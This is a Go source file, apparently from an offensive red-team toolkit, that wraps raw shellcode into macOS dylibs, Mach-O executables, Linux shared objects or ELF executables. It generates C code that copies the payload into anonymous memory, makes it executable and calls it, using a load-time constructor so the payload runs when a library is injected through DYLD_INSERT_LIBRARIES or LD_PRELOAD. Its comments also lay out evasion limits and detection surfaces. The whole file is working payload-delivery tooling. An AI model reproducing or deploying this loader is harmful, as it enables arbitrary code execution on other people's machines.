// Package scwrap wraps raw shellcode into a native container that a target
// platform will load and run: a dylib or Mach-O executable on macOS, a shared
// object or ELF executable on Linux.
//
// WHERE THIS SITS. loader/sc already wraps shellcode for Windows (DLL, XLL, CPL)
// using Nim and the Win32 injection techniques. That loader is Windows-amd64
// only and always will be — its techniques are NtUnmapViewOfSection, thread
// hijacking, early cascade. This package is the non-Windows half, and it is
// deliberately much simpler: no injection, no gates, no process hollowing. It
// maps the payload into its OWN process and jumps to it.
//
// WHY C AND A COMPILER RATHER THAN A HAND-BUILT MACH-O. Emitting a valid Mach-O
// dylib or ELF shared object by hand means load commands, segments, a symbol
// table and, for the dylib case, a correct __mod_init_func section. All of that
// is a large amount of code whose only job is to be accepted by the system
// loader — and a compiler already does it correctly. The generated C is returned
// in the Result so it can be read rather than trusted.
//
// THE COST, stated plainly: this needs a C compiler on the build host. There is
// no in-process fallback, and when the compiler is missing the error says which
// one was looked for instead of producing nothing.
package scwrap

import (
	"bytes"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"

	"internal/sync-mesh/pkg/scfit"
)

// Kind is the container to produce. These ids match pkg/scfit's matrix, so a
// mismatch between the catalogue and what can actually be built is a
// compile-time concern rather than a runtime surprise.
type Kind string

const (
	KindDylib    Kind = "dylib"
	KindMachOExe Kind = "macho-exe"
	KindSO       Kind = "so"
	KindELFExe   Kind = "elf-exe"
)

// Spec is one wrap request.
type Spec struct {
	Kind      Kind
	Platform  scfit.Platform
	Shellcode []byte
	// OutPath is where the artefact is written. A sensible extension is added
	// if it has none.
	OutPath string
	// CC overrides the compiler. Empty picks one: clang for a darwin target on
	// a darwin host, otherwise zig cc with an explicit -target.
	CC string
}

// Result describes what was produced.
type Result struct {
	Path     string   `json:"path"`
	Size     int      `json:"size"`
	Source   string   `json:"source"`
	Compiler string   `json:"compiler"`
	Argv     []string `json:"argv"`
	Entry    string   `json:"entry"`
	RestGaps []string `json:"restGaps"`
	// FileType is the `file`-style description read back from the artefact, so
	// the claim "this is a dylib" comes from the bytes rather than the request.
	FileType string `json:"fileType"`
}

// Wrap builds the container.
func Wrap(s Spec) (Result, error) {
	if len(s.Shellcode) == 0 {
		return Result{}, fmt.Errorf("scwrap: no shellcode")
	}
	if s.OutPath == "" {
		return Result{}, fmt.Errorf("scwrap: no output path")
	}

	// THE MATRIX DECIDES, not this function. Routing the check through scfit
	// means the refusal an operator sees here is the same one the UI shows and
	// the same one the build engine enforces.
	ok, why := scfit.Fit(string(s.Kind), s.Platform)
	if !ok {
		return Result{}, fmt.Errorf("scwrap: %s", why)
	}
	// And a payload this tree recognises overrides a wrong declaration: an
	// operator who declares linux and hands over our own darwin stub has made a
	// mistake that is cheap to catch and expensive to debug on the target.
	if got, note := scfit.Detect(s.Shellcode); got.Known() && got != s.Platform {
		return Result{}, fmt.Errorf("scwrap: declared %s but the payload is %s — %s",
			s.Platform, got, note)
	} else if !got.Known() && strings.Contains(note, "not raw shellcode") {
		return Result{}, fmt.Errorf("scwrap: %s", note)
	}

	isLib := s.Kind == KindDylib || s.Kind == KindSO
	src := genC(s.Shellcode, s.Platform, isLib)

	dir, err := os.MkdirTemp("", "scwrap")
	if err != nil {
		return Result{}, err
	}
	defer os.RemoveAll(dir)
	cPath := filepath.Join(dir, "wrap.c")
	if err := os.WriteFile(cPath, []byte(src), 0o600); err != nil {
		return Result{}, err
	}

	out := withExtension(s.OutPath, s.Kind)
	cc, argv, err := compilerFor(s, cPath, out, isLib)
	if err != nil {
		return Result{}, err
	}
	cmd := exec.Command(cc, argv...)
	cmd.Dir = dir
	if combined, err := cmd.CombinedOutput(); err != nil {
		return Result{}, fmt.Errorf("scwrap: %s failed: %w\n%s", cc, err, combined)
	}

	st, err := os.Stat(out)
	if err != nil {
		return Result{}, fmt.Errorf("scwrap: the compiler reported success but %s is not there: %w",
			out, err)
	}

	return Result{
		Path:     out,
		Size:     int(st.Size()),
		Source:   src,
		Compiler: cc,
		Argv:     argv,
		Entry:    entryOf(s.Kind),
		FileType: describeFile(out),
		RestGaps: gapsFor(s.Kind, s.Platform),
	}, nil
}

func entryOf(k Kind) string {
	switch k {
	case KindDylib, KindSO:
		return "__attribute__((constructor)) — runs when the library is loaded, before the " +
			"host's main()"
	default:
		return "main()"
	}
}

func withExtension(p string, k Kind) string {
	if filepath.Ext(p) != "" {
		return p
	}
	switch k {
	case KindDylib:
		return p + ".dylib"
	case KindSO:
		return p + ".so"
	default:
		return p
	}
}

// compilerFor picks a compiler and builds its argv.
//
// clang for a darwin target on a darwin host, because the system toolchain is
// the one that produces a dylib the system loader accepts without argument.
// zig cc otherwise, because it cross-compiles to linux from here with a single
// -target and no sysroot to install — the same reason the rest of this tree
// uses it.
func compilerFor(s Spec, cPath, out string, isLib bool) (string, []string, error) {
	if s.CC != "" {
		return s.CC, baseArgs(cPath, out, isLib, ""), nil
	}
	if s.Platform.OS == "darwin" && runtime.GOOS == "darwin" {
		cc, err := exec.LookPath("clang")
		if err != nil {
			return "", nil, fmt.Errorf("scwrap: a darwin target needs clang on this host: %w", err)
		}
		return cc, baseArgs(cPath, out, isLib, ""), nil
	}
	zig, err := exec.LookPath("zig")
	if err != nil {
		return "", nil, fmt.Errorf("scwrap: a %s target needs zig for cross-compilation "+
			"(brew install zig): %w", s.Platform.OS, err)
	}
	target := ""
	switch {
	case s.Platform.OS == "linux" && s.Platform.Arch == "arm64":
		target = "aarch64-linux-gnu"
	case s.Platform.OS == "linux" && s.Platform.Arch == "amd64":
		target = "x86_64-linux-gnu"
	default:
		return "", nil, fmt.Errorf("scwrap: no compiler mapping for %s", s.Platform)
	}
	args := append([]string{"cc", "-target", target}, baseArgs(cPath, out, isLib, target)...)
	return zig, args, nil
}

func baseArgs(cPath, out string, isLib bool, target string) []string {
	args := []string{"-O2", "-fPIC"}
	if isLib {
		args = append(args, "-shared")
	}
	// -Wl,-s strips on ELF; macOS ld wants -Wl,-x. Neither is load-bearing, so
	// a target without a known flag simply is not stripped rather than failing.
	if strings.Contains(target, "linux") {
		args = append(args, "-Wl,-s")
	}
	return append(args, "-o", out, cPath)
}

// genC produces the wrapper source.
//
// The payload is a C array rather than a linked blob: a .incbin needs a second
// assembler step and a section name that differs per platform, and the array
// compiles identically everywhere. The cost is compile time on large payloads,
// which matters for a 13 KB Bandit blob and not at all for a 70-byte stub.
func genC(sc []byte, p scfit.Platform, isLib bool) string {
	var b strings.Builder
	fmt.Fprintf(&b, "/* generated by pkg/scwrap for %s — do not edit */\n", p)
	b.WriteString("#include <string.h>\n#include <sys/mman.h>\n")
	if p.OS == "darwin" {
		// MAP_JIT plus the write-protect toggle is what Apple Silicon requires
		// for writable-then-executable memory. Without it, mprotect(PROT_EXEC)
		// on an anonymous page is refused under hardened runtime.
		b.WriteString("#include <pthread.h>\n")
	}
	b.WriteString("\nstatic const unsigned char payload[] = {\n")
	for i, c := range sc {
		if i%12 == 0 {
			b.WriteString("    ")
		}
		fmt.Fprintf(&b, "0x%02x,", c)
		if i%12 == 11 {
			b.WriteString("\n")
		} else {
			b.WriteString(" ")
		}
	}
	b.WriteString("\n};\n\n")

	b.WriteString("static void detonate(void) {\n")
	b.WriteString("    size_t n = sizeof payload;\n")
	b.WriteString("    size_t sz = (n + 0x3fff) & ~(size_t)0x3fff;\n")
	if p.OS == "darwin" {
		b.WriteString("    void *m = mmap(0, sz, PROT_READ|PROT_WRITE,\n")
		b.WriteString("                   MAP_PRIVATE|MAP_ANON|MAP_JIT, -1, 0);\n")
		b.WriteString("    if (m == MAP_FAILED) return;\n")
		b.WriteString("    pthread_jit_write_protect_np(0);\n")
		b.WriteString("    memcpy(m, payload, n);\n")
		b.WriteString("    pthread_jit_write_protect_np(1);\n")
	} else {
		b.WriteString("    void *m = mmap(0, sz, PROT_READ|PROT_WRITE,\n")
		b.WriteString("                   MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);\n")
		b.WriteString("    if (m == MAP_FAILED) return;\n")
		b.WriteString("    memcpy(m, payload, n);\n")
	}
	b.WriteString("    if (mprotect(m, sz, PROT_READ|PROT_EXEC) != 0) return;\n")
	b.WriteString("    ((void(*)(void))m)();\n")
	b.WriteString("}\n\n")

	if isLib {
		b.WriteString("/* The constructor runs while the host process is still starting up, which\n")
		b.WriteString("   is the point — and also the risk: an exec payload REPLACES that host\n")
		b.WriteString("   process, so whatever was being launched never runs. */\n")
		b.WriteString("__attribute__((constructor))\nstatic void init(void) { detonate(); }\n")
	} else {
		b.WriteString("int main(void) { detonate(); return 0; }\n")
	}
	return b.String()
}

// describeFile reads the artefact's magic back so the type claim comes from the
// bytes. Using the real `file` tool when it is there, and the magic number
// otherwise, keeps this useful on a stripped build host.
func describeFile(p string) string {
	if f, err := exec.LookPath("file"); err == nil {
		if out, err := exec.Command(f, "-b", p).Output(); err == nil {
			return strings.TrimSpace(string(out))
		}
	}
	b, err := os.ReadFile(p)
	if err != nil || len(b) < 4 {
		return "unreadable"
	}
	switch {
	case bytes.HasPrefix(b, []byte{0xCF, 0xFA, 0xED, 0xFE}):
		return "Mach-O 64-bit"
	case bytes.HasPrefix(b, []byte{0x7F, 'E', 'L', 'F'}):
		return "ELF"
	}
	return fmt.Sprintf("unrecognised (%02x %02x %02x %02x)", b[0], b[1], b[2], b[3])
}

func gapsFor(k Kind, p scfit.Platform) []string {
	common := []string{
		"THE PAYLOAD RUNS IN THIS PROCESS. There is no injection, no hollowing and no " +
			"separate target — the container maps the bytes into its own address space. " +
			"loader/sc does the injection work, and only for Windows.",
		"ANONYMOUS EXECUTABLE MEMORY IS THE DETECTION SURFACE. A writable-then-executable " +
			"anonymous mapping followed by a call into it is the behaviour every paired rule " +
			"keys on, and nothing here hides it.",
		"THE PAYLOAD IS A PLAIN C ARRAY in a .rodata-equivalent section. It is not encrypted, " +
			"not keyed and not compressed; pkg/shellcode and pkg/packer exist for that and are " +
			"not applied here.",
		"UNSIGNED. Nothing is code-signed, so on macOS Gatekeeper blocks it if it arrives with " +
			"a quarantine attribute, and on Linux nothing checks but nothing hides either.",
	}
	switch k {
	case KindDylib:
		return append(common,
			"DYLD_INSERT_LIBRARIES IS IGNORED for hardened-runtime, SIP-protected and "+
				"restricted binaries — which is most of the system. This works against "+
				"unsigned or ad-hoc-signed targets and against anything that dlopens it "+
				"deliberately.",
			"A CONSTRUCTOR THAT EXECS KILLS ITS HOST. The exec payload calls execve, which "+
				"replaces the process image, so the program the user launched never starts. "+
				"That is extremely visible.")
	case KindSO:
		return append(common,
			"LD_PRELOAD IS DROPPED for setuid and setgid binaries, and it is plainly visible "+
				"in /proc/<pid>/environ to anything that looks.",
			"A CONSTRUCTOR THAT EXECS KILLS ITS HOST, same as the dylib case.")
	case KindMachOExe, KindELFExe:
		return append(common,
			"A NEW PROCESS, with no parent to blend into and no persistence. The quietest "+
				"thing about it is that it is short-lived.")
	}
	return common
}
